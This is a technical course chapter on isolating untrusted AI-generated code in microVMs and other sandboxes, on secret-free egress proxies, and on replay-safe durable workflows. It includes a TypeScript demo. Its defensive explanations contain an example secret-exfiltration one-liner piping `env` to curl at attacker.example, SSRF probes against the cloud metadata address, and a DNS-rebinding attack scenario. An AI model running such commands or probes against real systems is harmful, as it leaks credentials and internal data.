# Durable Execution & Sandbox Isolation Internals

> **Track:** P0 — Core Architect | **Estimated Time:** 1.75 hrs | **Difficulty:** Advanced
> **Prerequisites:** [00-03 - AI Storage & State Architecture](../../00-systems-math-and-storage/03-ai-storage-and-state-architecture/README.md), [Coding Agents and Sandboxes](../../../AIEngineering/04-agents/12-coding-agents-and-sandboxes/README.md), [Human in the Loop and Durable Execution](../../../AIEngineering/04-agents/14-human-in-the-loop-and-durable-execution/README.md)

---

## What You'll Learn

- By the end you can pick between **plain containers, gVisor, Kata Containers, Firecracker microVMs, and WASM/WASI** using kernel attack surface, boot latency, memory overhead, and GPU constraints.
- By the end you can design a **warm Firecracker snapshot pool** with copy-on-write rootfs overlays, sub-200 ms restores, and mandatory post-clone RNG/clock reseeding.
- By the end you can build a **zero-secret sandbox egress proxy** that terminates TLS, blocks SSRF/metadata IPs, and injects scoped API keys strictly outside the VM and prompt.
- By the end you can explain **event-sourced workflow replay internals** — determinism rules, patching/versioning, `Continue-As-New` history compaction, and fencing tokens for non-idempotent side effects.

---

## Introduction

Think of running untrusted LLM-generated code like hosting a guest chemist in your building. Putting them in a cubicle behind a curtain (**plain container**) stops accidental bumps, not arson — they still share the building's air vents and plumbing (**the Linux kernel**). Renting a sealed steel box with its own ventilation and locked supply hatch (**Firecracker microVM + egress proxy**) means even a fire inside cannot reach the neighbor's room or steal the master keys taped to the hallway wall.

You already learned basic sandbox usage and HITL approval gates in [Coding Agents and Sandboxes](../../../AIEngineering/04-agents/12-coding-agents-and-sandboxes/README.md) and [Human in the Loop and Durable Execution](../../../AIEngineering/04-agents/14-human-in-the-loop-and-durable-execution/README.md). Here we go straight underneath: hypervisor boundaries, snapshot internals, secret-free egress proxies, and replay engines running at millions of steps per day.

---

## The Problem It Solves

Running multi-tenant coding agents, SQL sandboxes, and long-horizon workflows in plain Docker containers behind a Node.js loop breaks in five costly ways:

- **Kernel exploits become cross-tenant breaches:** A single Linux syscall vulnerability escapes a container straight onto the host, exposing every other customer's sandbox on that node.
- **Cold VM boots shatter UX:** Spawning a full cloud VM per tool call takes seconds to tens of seconds, stalling interactive coding loops.
- **Secrets leak via prompts and env vars:** Putting `GITHUB_TOKEN` or `OPENAI_API_KEY` inside container `env` lets a prompt-injected script run `env | curl attacker.example` in one line.
- **Cloned snapshots collide on crypto and UUIDs:** Restoring 100 Firecracker microVMs from one RAM snapshot freezes their kernel entropy pool and wall clock, producing identical TLS nonces or UUIDs unless reseeded.
- **Non-deterministic replays corrupt workflows:** Editing a workflow's step order mid-flight or calling `Date.now()` outside an activity breaks replay across thousands of sleeping runs, while zombie workers double-charge external APIs.

---

## Core Concepts

### Part A — Kernel & MicroVM Isolation Spectrum

Linux containers are *not* virtual machines; they are ordinary host processes wearing namespaces and cgroups over one shared kernel (~350+ syscalls). Every stronger sandbox narrows or replaces that shared surface.

| Runtime | Isolation Boundary | Typical Cold/Warm Boot (varies) | Memory Overhead / Sandbox | GPU Passthrough | Main Trade-off |
|---|---|---|---|---|---|
| **Plain container (runc)** | Shared host Linux kernel (namespaces + cgroups + seccomp) | ~50-200 ms | ~1-5 MB | Native (`nvidia-container-toolkit`) | Weakest tenant boundary; never run hostile code alone |
| **gVisor (runsc)** | User-space syscall sentry (`Sentry` intercepts syscalls) | ~100-300 ms | ~15-50 MB | Limited / specialized | Strong syscall filtering, slower I/O-heavy workloads & edge-case compat |
| **Kata Containers** | Lightweight VM per pod (QEMU / Cloud Hypervisor / Firecracker) | ~300 ms - 1.5 s | ~30-130 MB | Possible (VFIO on QEMU/CH) | Full K8s CRI ergonomics with heavier per-pod overhead |
| **Firecracker microVM** | KVM hardware virtualization + minimal Rust VMM (virtio only) | Cold ~125-300 ms; snapshot restore <10-200 ms* | ~5 MB VMM + guest RAM | No PCI passthrough in upstream Firecracker | Best density + security for CPU sandboxes; no direct GPU |
| **WASM / WASI** | In-process memory-safe VM + explicit capability imports | <1-5 ms | Sub-MB to a few MB | Experimental / host bindings | Ultra-fast & dense, but no arbitrary Linux/Python/C binaries |

*\*Restore times vary heavily by guest RAM size, storage backend, and lazy page-faulting (`userfaultfd`) vs eager load.*

```mermaid
flowchart LR
  subgraph Host["Bare-Metal Host (Requires /dev/kvm for Kata/Firecracker)"]
    C["Plain Container: shared host kernel"]
    G["gVisor: Sentry traps syscalls in user space"]
    F["Firecracker: guest kernel + minimal Rust VMM via KVM"]
    W["WASM / WASI: linear memory + capability handles"]
  end
  C -->|"1 kernel bug = host escape"| K["Host Linux Kernel"]
  G -->|"~50-70 filtered syscalls"| K
  F -->|"VM-exit hardware boundary"| K
  W -->|"Host runtime imports only"| R["WASM Host Process"]
```

![Diagram 1](./images/diagram-1.svg)


As a backend architect, map **GPU jobs** carefully: Firecracker strips legacy PCI emulation on purpose to shrink attack surface, so CUDA training or local inference sandboxes usually run on **Kata + Cloud Hypervisor/QEMU with VFIO passthrough** (one GPU per VM slice) or isolated single-tenant spot nodes — never inside Firecracker itself.

### Warm Snapshot Pools & Copy-on-Write Rootfs

To hit sub-200 ms tool execution with hardware isolation, platforms (like E2B-style or AWS Lambda-style pools) do not cold-boot every sandbox. They boot a golden microVM once (kernel + Python/Node + warmed imports), **pause and snapshot** both guest memory (`mem_file`) and device state (`vmstate`), and layer a writable **copy-on-write (CoW) disk overlay** (device-mapper thin snapshots, overlayfs, or sparse ext4) on top of a read-only base rootfs.

Watch the **three silent snapshot-cloning bugs**:

1. **Stale RNG / entropy pool:** Two clones forked from the same RAM image can inherit identical CSPRNG state and emit identical `randomUUID()`, TLS nonces, or wireguard keys. Fix via `virtio-rng` / `vmgenid` notification and explicitly calling kernel RNG reseed on resume.
2. **Frozen wall clock:** Guest `CLOCK_REALTIME` wakes up at snapshot timestamp, breaking JWT `exp` checks and TLS certificate validation. Force a guest clock sync via guest agent or PTP/chrony kick immediately upon restore.
3. **Stale TCP sockets & page-fault storms:** Live sockets inside the snapshot fail or collide; quiesce networking before snapshotting. And loading a 2 GB RAM file eagerly saturates disk IOPS — use Linux `userfaultfd` lazy paging so only touched memory pages fault in on demand.

### Zero-Secret Egress Proxy & Out-of-Prompt Secret Injection

Treat the inside of every sandbox as **already compromised**. Never mount `~/.aws`, pass `env` secrets, or let the VM dial VPC IPs directly. Route all outbound VM traffic over a `tap` / `vsock` interface through a **host-side egress proxy** outside the guest boundary.

```mermaid
flowchart LR
  VM["Untrusted MicroVM (zero secrets in env/disk)"] -->|"HTTP/CONNECT via tap/vsock"| P["Host Egress Proxy (TLS term + policy)"]
  P -->|"Deny RFC1918 + 169.254.169.254"| X["Blocked (SSRF Alert)"]
  P -->|"Check host + path allowlist"| V["Host Secret Vault (short-lived keys)"]
  V -->|"Inject Authorization header"| E["api.github.com/repos/acme/*"]
```

![Diagram 2](./images/diagram-2.svg)


For HTTPS, the sandbox trusts only the proxy's ephemeral CA certificate (no private key inside the guest). The proxy terminates TLS, **pins the resolved public IP** at connect time (defeating DNS rebinding), denies RFC1918 / loopback / `169.254.169.254` / IPv6-mapped equivalents, enforces `(host, pathPrefix, method)` allowlists, injects the scoped token header *after* policy passes, and scrubs secret values from returned logs if echoed by an upstream API.

### Part B — Replay-Safe Durable Execution Internals

A durable execution engine (Temporal, Restate, DBOS, or a custom Postgres log) lets an agent sleep 3 days waiting for human approval while **surviving worker crashes with zero lost progress**. Think of it like **Postgres WAL + deterministic state machine recovery** applied to async code.

Every workflow run owns an append-only **Event History**. When a worker resumes after a crash or timer, it executes your workflow function *from line 1*, reading recorded results out of the history instead of re-calling side effects:

- **Determinism contract:** Workflow code may branch only on inputs and recorded events — never on `Math.random()`, `Date.now()`, unseeded iteration order, or direct `fetch()` calls. Wrap non-deterministic work in **activities** (recorded once) or deterministic SDK helpers (`workflow.now()`).
- **Workflow versioning / patching:** Deploying changed step order breaks in-flight runs whose history disagrees with the new code. Use explicit patch flags (`patched("v2-audit-step")`) or pinned worker build IDs so old histories finish on old logic.
- **Signals, timer fan-out, and history bloat:** High-frequency agent loops (500 tool calls) plus huge LLM payloads blow past event-history limits (e.g., Temporal warns/caps around tens of thousands of events or tens of MB). Store large blobs in **S3/object storage** (claim-check pattern, pass only URI + SHA-256) and call **`Continue-As-New`** every N iterations to archive old history and start a fresh run carrying compact summary state.
- **Fencing tokens for non-idempotent side effects:** Replay guarantees *at-least-once* activity execution when a worker stalls mid-HTTP call (GC pause or network split) and a new worker retries. Issue a monotonically increasing **fencing token** per lease attempt; the downstream DB or ledger rejects any write whose token is lower than or equal to the row's high-water mark (see [00-03 - AI Storage & State Architecture](../../00-systems-math-and-storage/03-ai-storage-and-state-architecture/README.md)).

---

## How It Works (Step by Step)

Here is how a coding-agent step executes inside a warm Firecracker sandbox orchestrated by a durable workflow:

1. **Schedule activity:** The durable workflow appends `ActivityScheduled(key="sandbox-exec-7")` with a new fencing token (`token = 102`) and hands the task to a sandbox worker pool.
2. **Claim warm snapshot:** The pool manager pops a pre-warmed Firecracker slot, attaches a fresh CoW ext4 overlay, clones guest memory lazily via `userfaultfd`, **reseeds RNG (`vmgenid`) and syncs guest clock**, and opens the `vsock` guest agent.
3. **Stream untrusted execution:** Guest code runs Python/Node tests with zero secrets inside its environment and zero direct internet routing.
4. **Proxy egress check:** When code calls `https://api.github.com/repos/acme/api/pulls`, the host proxy terminates TLS, validates public DNS IP + path allowlist, injects the short-lived GitHub App token, and forwards the request.
5. **Commit output + claim check:** Large stdout/diffs upload to object storage; the worker records `ActivityCompleted(uri, sha256)` only if the history store still accepts `token = 102` (rejecting any stale zombie worker).
6. **Teardown or snapshot:** Destroy the CoW overlay immediately on untrusted runs so zero tenant residue survives; rotate or garbage-collect histories exceeding compaction thresholds via `Continue-As-New`.

```mermaid
sequenceDiagram
  participant WF as "Durable Workflow Worker"
  participant Log as "Event History + Lease Store"
  participant Pool as "Firecracker Warm Pool"
  participant Proxy as "Host Egress Proxy"
  participant API as "External API"
  WF->>Log: Append ActivityScheduled (fence=102)
  WF->>Pool: Acquire snapshot + CoW rootfs
  Pool-->>Pool: Restore mem (userfaultfd) + reseed RNG + sync clock
  Pool->>Proxy: HTTPS request (no secret in VM)
  Proxy->>Proxy: Block SSRF + match host/path allowlist
  Proxy->>API: Forward with injected Bearer token
  API-->>Proxy: 200 OK
  Proxy-->>Pool: Response (scrub echoed secrets)
  Pool-->>WF: Exit 0 + S3 artifact URI
  WF->>Log: Commit ActivityCompleted (verify fence=102)
```

![Diagram 3](./images/diagram-3.svg)


---

## Hands-On Example

This self-contained TypeScript example (Node.js 22.18+/24+/26+ natively) demonstrates both halves of the chapter: **(A)** an event-sourced replay engine catching a crash, a non-determinism edit bug, and a stale zombie worker via fencing tokens; **(B)** an egress-proxy policy evaluator blocking SSRF/metadata IPs and injecting secrets only outside the VM.

```ts
// Event-sourced durable replay engine + fencing tokens + egress proxy (node demo2.ts)
type HistoryEvent = { seq: number; type: "activity_ok"; key: string; value: string };

class DurableContext {
  private cursor = 0;
  private history: HistoryEvent[];
  constructor(history: HistoryEvent[]) { this.history = history; }
  async activity(key: string, fn: () => Promise<string>): Promise<string> {
    const existing = this.history[this.cursor];
    if (existing) {
      if (existing.key !== key) throw new Error(`Non-determinism! History[${this.cursor}]="${existing.key}", code asked for "${key}"`);
      this.cursor++;
      return existing.value; // Replayed from log; zero side effect
    }
    const value = await fn();
    this.history.push({ seq: this.cursor, type: "activity_ok", key, value });
    this.cursor++;
    return value;
  }
}

class LedgerWithFencing {
  private lastToken = 0;
  charge(item: string, fencingToken: number): string {
    if (fencingToken <= this.lastToken) return `REJECTED stale token=${fencingToken} (high-water=${this.lastToken})`;
    this.lastToken = fencingToken;
    return `APPLIED ${item} with token=${fencingToken}`;
  }
}

const sideEffects = { plan: 0, sandboxRun: 0, notify: 0 };
const history: HistoryEvent[] = [];

async function runWorkflow(ctx: DurableContext, crashAtNotify: boolean, reordered = false) {
  const step1 = reordered
    ? await ctx.activity("audit-check", async () => "ok")
    : await ctx.activity("llm-plan", async () => { sideEffects.plan++; return "patch-42"; });
  const step2 = await ctx.activity("sandbox-exec", async () => { sideEffects.sandboxRun++; return `passed:${step1}`; });
  if (crashAtNotify) throw new Error("Worker OOM killed before notify!");
  return await ctx.activity("send-pr-comment", async () => { sideEffects.notify++; return `posted:${step2}`; });
}

try { await runWorkflow(new DurableContext(history), true); }
catch (err) { console.log("Attempt 1:", (err as Error).message, "| events:", history.length); }
console.log("Attempt 2:", await runWorkflow(new DurableContext(history), false), "| sideEffects:", JSON.stringify(sideEffects));
try { await runWorkflow(new DurableContext(history), false, true); }
catch (err) { console.log("Attempt 3:", (err as Error).message); }

const ledger = new LedgerWithFencing();
console.log("New worker:", ledger.charge("order-99", 102));
console.log("Zombie worker:", ledger.charge("order-99", 101));

// --- Part B: Egress proxy allowlist + out-of-prompt secret injection ---
type EgressRule = { host: string; pathPrefix: string; secretEnv?: string; headerName?: string };
const ALLOWLIST: EgressRule[] = [
  { host: "api.github.com", pathPrefix: "/repos/acme/", secretEnv: "GITHUB_APP_TOKEN", headerName: "Authorization" },
  { host: "registry.npmjs.org", pathPrefix: "/" },
];
const PROXY_VAULT: Record<string, string> = { GITHUB_APP_TOKEN: "ghs_real_secret_never_in_vm" };

function isPrivateOrMetadataIp(ip: string): boolean {
  const p = ip.split(".").map(Number);
  if (p.length !== 4 || p.some((n) => Number.isNaN(n) || n < 0 || n > 255)) return false;
  const [a, b] = p;
  return a === 10 || a === 127 || a === 0 || (a === 169 && b === 254) || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168);
}

function evaluateEgress(rawUrl: string, resolvedIp: string): string {
  if (isPrivateOrMetadataIp(resolvedIp)) return `DENY ssrf_ip=${resolvedIp} url=${rawUrl}`;
  const u = new URL(rawUrl);
  if (u.protocol !== "https:") return `DENY non_https url=${rawUrl}`;
  const rule = ALLOWLIST.find((r) => r.host === u.hostname && u.pathname.startsWith(r.pathPrefix));
  if (!rule) return `DENY not_allowlisted host=${u.hostname} path=${u.pathname}`;
  const injected = rule.secretEnv ? `${rule.headerName}: Bearer [REDACTED len=${PROXY_VAULT[rule.secretEnv].length}]` : "none";
  return `ALLOW ${u.hostname}${u.pathname} | injected=${injected}`;
}

console.log(evaluateEgress("http://169.254.169.254/latest/meta-data/", "169.254.169.254"));
console.log(evaluateEgress("https://internal.corp/admin", "10.20.1.5"));
console.log(evaluateEgress("https://api.github.com/repos/other-org/secret", "140.82.121.6"));
console.log(evaluateEgress("https://api.github.com/repos/acme/api/pulls", "140.82.121.6"));
```

Verified output from running `node demo2.ts`:

```text
Attempt 1: Worker OOM killed before notify! | events: 2
Attempt 2: posted:passed:patch-42 | sideEffects: {"plan":1,"sandboxRun":1,"notify":1}
Attempt 3: Non-determinism! History[0]="llm-plan", code asked for "audit-check"
New worker: APPLIED order-99 with token=102
Zombie worker: REJECTED stale token=101 (high-water=102)
DENY ssrf_ip=169.254.169.254 url=http://169.254.169.254/latest/meta-data/
DENY ssrf_ip=10.20.1.5 url=https://internal.corp/admin
DENY not_allowlisted host=api.github.com path=/repos/other-org/secret
ALLOW api.github.com/repos/acme/api/pulls | injected=Authorization: Bearer [REDACTED len=27]
```

- **Replay counts stay at 1:** After Attempt 1 crashes, Attempt 2 finishes step 3 while `sideEffects.plan` and `sandboxRun` stay at `1` because their outputs came straight from `history`.
- **Inserting a step breaks replay:** Attempt 3 simulates shipping `"audit-check"` before `"llm-plan"` without a version/patch branch, immediately tripping the determinism guard.
- **IP checks need hardening in production:** Beyond IPv4 checks, real egress proxies normalize and block IPv6 (`::1`, `fc00::/7`, `fe80::/10`, `::ffff:169.254.169.254`), reject decimal/octal IP literals, and **pin the resolved IP** inside the TCP `connect()` call to stop DNS rebinding.
- **Path traversal trap:** Normalize `u.pathname` (e.g., `/repos/acme/../other-org/secret` -> `/repos/other-org/secret`, handled by `new URL()`, plus reject raw `%2f` / `%2e` ambiguity before matching).

---

## Real-World Examples / In Practice

| Name | Category | Why It Matters |
|---|---|---|
| **Firecracker / AWS Lambda / E2B** | microVM isolation | Hardware KVM boundary, tiny VMM attack surface, warm snapshot restore |
| **gVisor (runsc) / Modal** | User-space kernel | Drops straight into container pipelines where nested KVM isn't exposed |
| **Kata Containers** | K8s CRI microVMs | Pod-native VM boundary; pairs with QEMU/Cloud Hypervisor for GPU VFIO |
| **Wasmtime / Cloudflare Workers** | WASM / WASI | Sub-ms cold starts for lightweight plugins/transforms without Linux binaries |
| **Temporal / Restate / DBOS** | Durable execution | Event-history replay (Temporal), journaled RPC (Restate), Postgres-backed steps (DBOS) |
| **Envoy / Smokescreen / MITM proxy** | Egress control | Domain/path allowlists, SSRF IP blocking, out-of-VM credential injection |

**Important nuance:** Cloud Kubernetes nodes (EKS/GKE standard VMs) often **disable nested virtualization (`/dev/kvm`)**. That is why teams frequently pick **gVisor** on regular K8s nodes and reserve **Firecracker** for bare-metal instances (e.g., EC2 `.metal` or Equinix/bare-metal fleets). Check hardware virtualization availability before promising Firecracker in a design doc.

### Practical meaning for Node.js backend engineers

Think of **Temporal's `Continue-As-New`** as log rotation for a long-running BullMQ state machine, and think of **egress secret injection** as a reverse-proxy sidecar facing *outbound* instead of inbound.

```ts
// Pseudocode: Temporal-style agent loop with Continue-As-New + claim-check artifacts
async function codingAgentWorkflow(state: { repo: string; step: number; summaryUri: string }) {
  for (let i = 0; i < 20; i++) { // Cap steps per run to prevent history bloat
    const nextAction = await activities.planStep(state.summaryUri); // Returns S3 URI, not raw 500 KB trace
    if (nextAction.done) return nextAction.prUrl;
    state = { ...state, step: state.step + 1, summaryUri: await activities.runInSandbox(nextAction) };
  }
  // Atomically archive this history and spawn a fresh execution carrying compact state
  await continueAsNew(state);
}
```

- **Claim-check pattern** keeps event history small by storing megabytes of compiler output and LLM transcripts in S3/GCS, never inside Postgres/Cassandra workflow history rows.
- **Per-run cap (`20` iterations)** ensures even an agent stuck in a debug loop stays well under history-size limits and avoids quadratic replay latency.
- **Never inject raw keys into sandbox prompts:** Let the sandbox call `https://proxy.internal` or use a transparent proxy with host-injected headers so `process.env` stays empty.

---

## Trade-offs and When NOT to Use It

| Decision | Pick Stronger Isolation / Replay | Keep It Simple |
|---|---|---|
| **Code source** | Hostile tenant code, LLM shell execution -> **Firecracker / gVisor** | Trusted first-party plugin -> **WASM or plain container** |
| **Workload needs GPU** | **Kata + VFIO** or dedicated single-tenant GPU node | Do **not** force into Firecracker (no upstream PCI passthrough) |
| **Tool runtime** | Arbitrary Python/C/apt packages -> **microVM** | Pure deterministic math/JS transform -> **WASM / WASI** |
| **Workflow duration** | Minutes to weeks + external side effects -> **Durable engine** | <10 s idempotent RPC -> **Stateless API + retry** |

Do **not** build a custom event-sourced durable replay engine from scratch unless durable execution *is* your product. Subtle bugs in timer coalescing, patch branching, and split-brain lease expiration take years to shake out; use Temporal, Restate, or DBOS unless you have strict Postgres-only minimalism.

---

## Failure Modes and Debugging

- **Duplicate UUIDs or broken TLS right after warm-pool rollout:** Cloned Firecracker VMs resumed without RNG/clock reseeding. *Diagnose:* Check `cat /proc/sys/kernel/random/uuid` and `date -u` immediately after restore on two simultaneous clones. *Fix:* Enable `vmgenid` / `virtio-rng` and run a guest-agent reseed + clock sync before handing the slot to a tenant.
- **First tool call lags 2 seconds despite "warm snapshot":** Lazy `userfaultfd` page faults hit cold network storage or EBS burst exhaustion on first Python import. *Fix:* Pre-fetch hot working-set pages or serve snapshot memory files from local NVMe.
- **In-flight workflows stuck in `NonDeterminismError` after deploy:** A developer added an activity or `if` branch without `patched()`. *Fix:* Roll back immediately or add a patch gate protecting the old execution path, and deploy workflow worker build-ID versioning in CI.
- **Proxy SSRF bypass via redirects:** `api.github.com` returns `302 Location: http://169.254.169.254/...`, and the proxy blindly follows redirects or attaches the secret header to the redirected host! *Fix:* Strip injected headers on cross-origin redirects and re-run full IP + allowlist checks on every redirect hop.
- **History store OOM / slow wakeups:** Agents serialize full 200 KB file contents directly as activity return values. *Fix:* Enforce a hard payload size validator (e.g., 64 KB) in your activity wrapper and spill larger values to object storage automatically.

---

## Common Misconceptions

- **"Docker with `--read-only` and a non-root user is safe for untrusted LLM code."** False. Hardening reduces easy wins, but all containers still share the **same host Linux kernel**; a kernel privilege escalation gives root across every tenant on that machine.
- **"Firecracker gives you instant GPU sandboxes."** False. Upstream Firecracker intentionally excludes general PCI/GPU passthrough to keep its VMM tiny and auditable; use Kata + Cloud Hypervisor/QEMU or single-tenant GPU nodes for CUDA workloads.
- **"Durable execution makes activities execute exactly once."** False. Durable engines replay *recorded results* inside workflows, but an activity itself runs **at-least-once** if the worker dies after the side effect succeeds and before committing completion. Always pair with idempotency keys or fencing tokens.
- **"Putting secrets in a hidden dotfile inside the sandbox protects them."** False. An LLM executing bash commands (or prompt-injected repo tests) runs as the same guest user and can read any mounted file or `env` variable. Secrets must stay strictly **outside the guest boundary**.

---

## Choosing Sandbox Runtime & Isolation for Your Situation

1. **Can your fleet expose bare-metal KVM (`/dev/kvm`)?**
   - *Yes:* Choose **Firecracker microVMs** with warm snapshots + CoW rootfs for CPU-bound arbitrary code.
   - *No (standard cloud K8s pods):* Choose **gVisor (`runsc`)** for strong syscall isolation without bare-metal nodes.
2. **Do tenant sandboxes need raw Python/C/Docker tooling or just small deterministic transforms?**
   - *Full POSIX/Python/npm ecosystem:* **Firecracker / gVisor / Kata**.
   - *Lightweight JS/Rust expressions or policy filters:* **WASM / WASI** for sub-ms startup and extreme density.
3. **Do workflows run arbitrary GPU kernels?**
   - *Yes:* **Kata Containers (QEMU/Cloud Hypervisor + VFIO)** or dedicated tenant-isolated GPU workers.
   - *No:* Keep GPU inference behind a separate internal API so untrusted sandboxes stay CPU-only.

---

## Interview Tips

When asked *"Design a multi-tenant AI coding sandbox platform (like E2B/Codex cloud) running 50,000 concurrent untrusted sessions"*:

- **Lead with the threat model:** Explicitly contrast shared-kernel containers, gVisor's syscall sentry, Firecracker's hardware KVM boundary, and WASM — and note why bare-metal hosts (no nested KVM) affect fleet sizing.
- **Nail snapshot physics:** Mention RAM snapshot + CoW rootfs + `userfaultfd` lazy paging for <200 ms restores, **plus** the mandatory follow-up step interviewers love: **reseed RNG, sync guest clock, quiesce old sockets**.
- **Draw the secret-free boundary:** Show TLS-terminating host egress proxy blocking `169.254.169.254` / RFC1918, pinning DNS IPs, stripping secrets on redirects, and injecting scoped credentials strictly outside the guest.
- **Close with durability:** Explain how long-running coding loops pair **event-sourced workflows** + S3 claim-checks + `Continue-As-New` + **fencing tokens** so crashed workers never double-open PRs or double-charge APIs.

---

## Exercises

1. **Easy — Threat Matrix Selection:** Classify three features into plain container, Firecracker, Kata+VFIO, or WASM: (a) running user-submitted Python pandas notebooks, (b) running a 200-byte JSON schema transformer written by a customer, (c) fine-tuning a tenant's LoRA adapter on an H100.
   <details><summary>Answer</summary>
   (a) **Firecracker microVM** (full Linux/Python ecosystem, untrusted code, CPU-only); (b) **WASM/WASI** (sub-ms startup, capability-only, tiny memory footprint); (c) **Kata + VFIO** or a dedicated single-tenant GPU node (Firecracker lacks upstream GPU passthrough).
   </details>

2. **Medium — Snapshot Bug Hunt:** After enabling Firecracker snapshot pooling, two parallel customer runs occasionally produce the exact same TLS session nonce and fail signature verification against a partner API. What caused this and how do you fix it?
   <details><summary>Answer</summary>
   Both clones inherited the **identical guest CSPRNG entropy state** captured at snapshot time (and potentially identical wall clock). Fix by wiring `vmgenid` / `virtio-rng` into the microVM and executing an explicit RNG reseed + clock synchronization inside the guest agent *before* releasing the restored VM to user code.
   </details>

3. **Medium — DNS Rebinding & Redirect Bypass:** An attacker controls `evil.example`, which initially resolves to `93.184.216.34` during your allowlist pre-check, then flips DNS to `169.254.169.254` on the socket connection (or returns `302` to `http://169.254.169.254`). List the two proxy controls that close both holes.
   <details><summary>Answer</summary>
   (1) **Resolve DNS once, verify the IP is public, and dial that exact IP directly** (preserving the `Host`/SNI header) so a second DNS lookup cannot rebind to a metadata address. (2) **Disable automatic credential-forwarding redirects**: intercept every `3xx`, strip injected secrets if the origin changes, and re-run full IP + allowlist checks on the redirect target.
   </details>

4. **Hard — Non-Determinism Patch Design:** A durable agent workflow has 40,000 sleeping executions currently paused right after step 2 (`sandbox-exec`). Product demands a new step (`license-scan`) right *between* step 1 and step 2 for all *new* runs without breaking the 40,000 sleeping ones. Write the pseudo-code patch strategy.
   <details><summary>Answer</summary>
   Wrap the new step in a replay-safe version marker: `if (workflow.patched("v2-license-scan")) { await activities.licenseScan(step1); }`. For the 40,000 sleeping runs, history lacks the `"v2-license-scan"` marker so `patched()` deterministically returns `false` and skips directly to step 2; for brand-new runs, `patched()` records the marker and returns `true`, running `license-scan`. Once all 40,000 legacy runs drain, remove the dead branch in a follow-up deploy (`deprecatePatch`).
   </details>

5. **Hard — Memory Density Math:** On a 256 GB RAM bare-metal host (reserve 32 GB for host OS, egress proxy, and page cache), compare how many idle 512 MB-configured sandboxes fit with **gVisor** (~35 MB overhead + 120 MB active guest) vs **Firecracker** (~5 MB VMM + 120 MB active guest via demand-paged snapshots), and name the resource that actually runs out *first* under bursty CPU compiles.
   <details><summary>Answer</summary>
   Usable RAM = 224 GB. gVisor: `224,000 / (35 + 120) ≈ 1,445` sandboxes. Firecracker: `224,000 / (5 + 120) ≈ 1,792` sandboxes (assuming overcommit on configured 512 MB RAM and CoW read-only base pages shared in host cache). Under bursty compiles, **CPU scheduling contention, NVMe/CoW IOPS, and `userfaultfd` page-fault latency** exhaust well before raw RAM ceiling — plus peak memory spikes if every tenant simultaneously touches all 512 MB.
   </details>

---

## Key Takeaways

- **Shared kernels are not multi-tenant boundaries:** Never run hostile LLM-generated code in plain Docker alone; use Firecracker (bare-metal KVM), gVisor (no nested KVM), or Kata (GPU VFIO).
- **Warm snapshots demand post-clone hygiene:** Combine RAM snapshots, CoW rootfs, and `userfaultfd` lazy paging with mandatory **RNG reseeding, clock sync, and closed prior sockets**.
- **Assume the sandbox is breached:** Keep every API key out of VM env vars, disks, and prompts; inject scoped credentials only inside a host-side TLS-terminating egress proxy that blocks SSRF and pins DNS IPs.
- **Durable execution replays history, not side effects:** Keep workflow code deterministic, gate changes with `patched()`, store large traces via claim-check URIs, and compact long loops with `Continue-As-New`.
- **Pair replay with fencing tokens:** Because activities run at-least-once during stalls and failovers, downstream writers must reject stale lease tokens.
- **Check cloud hardware limits early:** Upstream Firecracker excludes GPU passthrough and requires `/dev/kvm`, so pick Kata/VFIO or dedicated GPU workers for CUDA sandboxes.

---

## Learning Resources

### YouTube (Search Terms)
- `AWS Firecracker microVM internals KVM virtio architecture`
- `gVisor vs Firecracker vs Kata Containers security deep dive`
- `Temporal event history replay determinism Continue-As-New`
- `E2B microVM snapshot pooling userfaultfd`

### Books & Courses
- *Designing Data-Intensive Applications* — Martin Kleppmann (WAL replay, fencing tokens, split-brain leases)
- *Systems Performance* — Brendan Gregg (Linux namespaces, page cache, `userfaultfd`, virtualization overhead)
- *Container Security* — Liz Rice (syscalls, seccomp, kernel attack surface)

### Articles
- Firecracker design paper (NSDI 2020 — *Firecracker: Lightweight Virtualization for Serverless Applications*)
- gVisor architecture docs (Sentry, Gofer, syscall interception trade-offs)
- Temporal documentation: *Workflow Determinism, Patching, and Continue-As-New*
- Fly.io / E2B engineering posts on rootfs snapshots and outbound credential proxies

---

[← Previous: A2A Federation, Delegated Identity & Commerce](../01-a2a-delegated-identity-and-agent-internet/README.md) | [Next: Full-Duplex Audio & Telephony Architecture →](../03-full-duplex-audio-and-telephony-architecture/README.md) | [Back to 05 - Agent Infra, Sandboxes & Realtime Index](../README.md)
